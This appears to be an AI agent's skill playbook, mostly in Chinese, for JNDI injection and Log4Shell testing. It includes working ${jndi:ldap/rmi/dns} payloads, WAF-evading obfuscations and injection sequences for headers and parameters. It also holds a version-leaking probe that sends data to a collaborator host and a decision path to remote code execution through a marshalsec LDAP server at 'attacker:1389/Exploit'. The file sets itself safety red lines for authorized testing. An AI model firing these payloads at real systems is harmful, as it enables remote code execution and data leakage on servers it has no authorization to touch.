---
name: jndi-injection
description: >-
  JNDI injection playbook. Use when Java applications perform JNDI lookups with attacker-controlled names, especially via Log4j2, Spring, or any code path reaching InitialContext.lookup().
---

> **P3-CORE-SPLIT**：本 playbook 已拆分为薄核心 + 参考文件。完整核心机制·攻击向量·JDK 版本绕过·各类工具链命令（marshalsec/JNDI-Injection-Exploit/RogueJndi）·Log4Shell 全量载荷与混淆·其他 JNDI sink 见 `references/jndi_injection_details.md`；本文件只保留**可执行核心**（网页流适配 · 速查 · 路由 · 指纹判定表 · 检测方法树 · 测试清单）。具体 LDAP/RMI 参考服务器命令、WAF 绕过字典、CVE 利用步骤按需 Read 该参考文件。

> **网页流执行适配（落实 sec-workflow §0.1 铁律 #2 · 强制）**：完整约束见 `sec-workflow/references/playbook_contract.md` §网页流适配（secbrowser 唯一底座、RPC 单一真相源 `secbrowser-agent/references/api.md`、禁止手拼重放）。


> **本类 secbrowser 验证思路**：按下述 ①–⑦ 步执行（secbrowser 唯一执行底座）。
> ① **怎么想（思路来源）**：JNDI/LDAP 注入的判据是「**服务端把用户输入当成了可解析的 Java 命名对象**」，因此要问：**这个输入最终被 `InitialContext.lookup()` / `NamingContext` 之类消费了吗**。入口按可达性：JNDI 数据源配置（`jndi.properties` 类参数被外部可控）· 表达式/OGNL/EL 注入里落地 `${jndi:...}`（Log4Shell 一族的注入点）· 序列化链触发 `InitialContext`（见 `deserialization-insecure`）· RMI/LDAP 注册中心参数 · 老旧 Web 控制台/JMX/管理端点（未授权暴露极高危）。**Log4j 一族的价值在于：注入点常常是"日志里出现用户输入"（用户名、User-Agent、文件名、路径），不一定是业务参数**。
>
> ② **怎么构造（变形清单）**：
> - Log4Shell 族（注意版本与"已移除该特性"的 JDK/组件）：`${jndi:ldap://$OOB_HOST/<probe>}` · `${jndi:rmi://$OOB_HOST/<port>/<probe>}` · `${jndi:dns://$OOB_HOST/<probe>}` · 混淆绕过（大小写/字符集/`${${lower:j}ndi:...}` 变量拼接类）· 分段拼接（应用层把 `${` + `jndi:` + `...` 拼起来绕过黑名单）
> - 头/路径类注入点：User-Agent · Referer · X-Forwarded-For · 文件名/上传路径 · 日志中的用户名 —— **这些最容易漏，因为看起来"不是参数"**
> - 弱协议判别：先 `ldap://`（被动，只看回连）→ 确认后再考虑是否需要更强协议
> - 变形批量：`${jndi:` 头 + 协议变体 + 混淆形式做字典一次跑齐
> - **绝不使用真实恶意 LDAP/RMI 服务器**（如 `jndi.factory.exploit` 那类反序列化利用）—— 只打自控 OOB
>
> ③ **怎么判成功/失败信号**：
> - 唯一可靠信号：**`webhook.list` 出现来自目标的回连**（LDAP/RMI/DNS 任一），回连里带探针名 → 证明服务端真的发起了命名解析
> - 失败信号：回显报错含 `ClassNotFound` / `no such object` 但**无 OOB 回连** → 名字解析发起但被本地拦；此时**不要往"利用"方向深挖**，先记录"存在解析行为"
> - 日志面证据：服务端错误日志/响应出现 `javax.naming` / `LdapCtx` 字样（**不主动读服务器日志**，仅从响应错误串判断）
> - 版本判定：`recon.fingerprint` 看目标技术栈与组件版本，标注"版本 + 特性是否被移除"的结论（**版本存在 ≠ 触发路径可达**）
>
> ④ **失败换哪个维度**：① 换注入点维度（业务参数 → 头部 → 文件名 → 路径）② 换协议维度（ldap→rmi→dns，先弱后强）③ 换混淆维度（大小写/拼接/变量展开）④ 换判定手段（回显不通就纯靠 OOB）⑤ 换入口形态（业务接口 → 未授权管理端点）
>
> ⑤ **具体 RPC 序列**：
> ```
> # 1) 摸技术栈与版本（判断特性是否还在）
> recon.fingerprint {"host":"<host>"}
> packet.search {"query":"JNDI|jndi|ldap|rmi|naming"}     # 页面/响应里的线索
> # 2) 找"看起来不是参数"的注入点：User-Agent / Referer / 文件名
> repeater.send {"request":{"method":"GET","url":"<目标页?ZZQ7>","headers":{"User-Agent":"${jndi:ldap://$OOB_HOST:<port>/ua-probe}"}}}
> repeater.send {"request":{"method":"GET","url":"<目标页>","headers":{"Referer":"http://x/${jndi:ldap://$OOB_HOST:<port>/ref-probe}"}}}
> # 3) 参数类注入点
> webhook.start {"port":0}
> repeater.send {"request":{"method":"GET","url":"<目标页?p=${jndi:ldap://$OOB_HOST:<port>/param-probe>"},"includeBody":false}
> # 4) 协议/混淆变体批量
> intruder.run {"target":{"url":"<目标页?p=§>"},
>   "payloads":["${jndi:ldap://$OOB_HOST:<port>/a}","${jndi:rmi://$OOB_HOST:<port>/b}","${jndi:dns://$OOB_HOST/c}",
>               "${${lower:j}ndi:ldap://$OOB_HOST:<port>/d}","${"j"+"ndi"}:ldap://$OOB_HOST:<port>/e}"],
>   "mode":"sniper","onlyAnomalies":true,"autoThrottle":true}
> # 5) 未授权管理端点（JMX/管理控制台）只做 GET 探测
> repeater.send {"request":{"method":"GET","url":"<管理端点候选>"},"includeBody":false}
> webhook.list {}
> ```
>
> ⑥ **判定的硬门槛**：必须有**目标侧回连**（OOB 命中）或明确的命名解析异常证据。仅有"版本受影响"/"参数可控"/"出现 `${jndi:` 字符串"**不构成发现**——报告中必须写出探针名与回连时间。
>
> ⑦ **红线（严格）**：**绝不搭建/使用任何真实恶意 LDAP/RMI 服务**，**不携带 `jndi.factory.*` 之类反序列化利用参数**，**不落地恶意 class/jar**；只用本地 `webhook.start` 起 DNS/HTTP 侧接收；不回连第三方 JNDI/LDAP 探测服务；不扫内网 LDAP 端口。

**执行契约（照 sec-workflow 执行）**：完整执行契约见 `sec-workflow/references/playbook_contract.md` §执行契约（载荷原样使用、落库前对照 checklist·CWE·OWASP·评级、对齐 `sec-report` §1.1）。

### 速查（基于原文）

- **触发关键词**：JNDI 注入、Log4Shell、InitialContext.lookup、RMI/LDAP
- **核心检测**：
```text
${jndi:dns://TOKEN.collab.net}
```
- **验证要点**：
  - 发送 DNS-only 探针 `${jndi:dns://TOKEN.collab.net}`，DNS 命中即确认 JNDI 求值
  - 用 `${jndi:ldap://${sys:java.version}.TOKEN.collab.net}` 判定 JDK 版本
  - JDK < 8u191：marshalsec LDAP 远程类 → 直接 RCE
  - JDK >= 8u191：LDAP 序列化 gadget / BeanFactory+EL / JRMPListener
  - WAF 拦截 `${jndi:...}` → 尝试混淆 `${${lower:j}ndi:...}`

# SKILL: JNDI Injection — Expert Attack Playbook

> **AI LOAD INSTRUCTION**: Expert JNDI injection techniques. Covers lookup mechanism abuse, RMI/LDAP class loading, JDK version constraints, Log4Shell (CVE-2021-44228), marshalsec tooling, and post-8u191 bypass via deserialization gadgets. Base models often confuse JNDI injection with general deserialization — this file clarifies the distinct attack surface.

## 0. RELATED ROUTING

- [deserialization-insecure](../deserialization-insecure/SKILL.md) when JNDI leads to deserialization (post-8u191 bypass path)
- [expression-language-injection](../expression-language-injection/SKILL.md) when the JNDI sink is reached via SpEL or OGNL expression evaluation

---

## 1. 指纹与判定表（FINGERPRINTING）

### JDK 版本约束与绕过

| JDK Version | RMI Remote Class | LDAP Remote Class | Bypass |
|---|---|---|---|
| < 8u121 | YES | YES | Direct class loading |
| 8u121 – 8u190 | NO (`trustURLCodebase=false`) | YES | Use LDAP vector |
| >= 8u191 | NO | NO | Return serialized gadget object via LDAP |
| >= 8u191 (alternative) | NO | NO | `BeanFactory` + EL injection |

### 其他 JNDI Sink（Log4j 之外）

| Product / Framework | Sink |
|---|---|
| Spring Framework | `JndiTemplate.lookup()` |
| Apache Solr | Config API, VelocityResponseWriter |
| Apache Druid | Various config endpoints |
| VMware vCenter | Multiple endpoints |
| H2 Database Console | JNDI connection string |
| Fastjson | `@type` + `JdbcRowSetImpl.setDataSourceName()` |

> 完整核心机制、攻击向量（RMI/LDAP/DNS）、JDK 版本绕过步骤、各类工具链命令、Log4Shell 全量载荷与混淆、其他 sink 利用细节 → `references/jndi_injection_details.md`（需要时显式 Read）。

---

## 2. 检测方法树（DETECTION METHODOLOGY）

```
Suspected JNDI injection point?
├── Send DNS-only probe: ${jndi:dns://TOKEN.collab.net}
│   └── DNS hit? → Confirmed JNDI evaluation
│
├── Determine JDK version:
│   └── ${jndi:ldap://${sys:java.version}.TOKEN.collab.net}
│
├── JDK < 8u191?
│   ├── Start marshalsec LDAP server with remote class
│   └── ${jndi:ldap://attacker:1389/Exploit} → direct RCE
│
├── JDK >= 8u191?
│   ├── LDAP → serialized gadget (need gadget chain on classpath)
│   ├── BeanFactory + EL (need Tomcat on classpath)
│   └── JRMPListener via ysoserial
│
└── WAF blocking ${jndi:...}?
    └── Try obfuscation: ${${lower:j}ndi:...}
```

---

## 3. 测试清单（TEST CHECKLIST）

- [ ] 发送 DNS-only 探针 `${jndi:dns://TOKEN.collab.net}`，确认 OOB 回连（唯一可靠判定）
- [ ] 用 `${jndi:ldap://${sys:java.version}.TOKEN.collab.net}` 判定 JDK 版本与特性是否还在
- [ ] 覆盖"非参数"注入点：User-Agent / Referer / X-Forwarded-For / 文件名 / 日志中的用户名
- [ ] 混淆变体批量：`${${lower:j}ndi:...}`、变量拼接、分段拼接绕 WAF
- [ ] JDK >= 8u191 时记录绕过路径（序列化 gadget / BeanFactory+EL / JRMPListener）
- [ ] 未授权管理端点（JMX/控制台）只做 GET 探测，不深挖
- [ ] **红线**：绝不搭建/使用真实恶意 LDAP/RMI 服务、不落地恶意 class/jar、不扫内网 LDAP 端口；报告须含探针名 + 回连时间
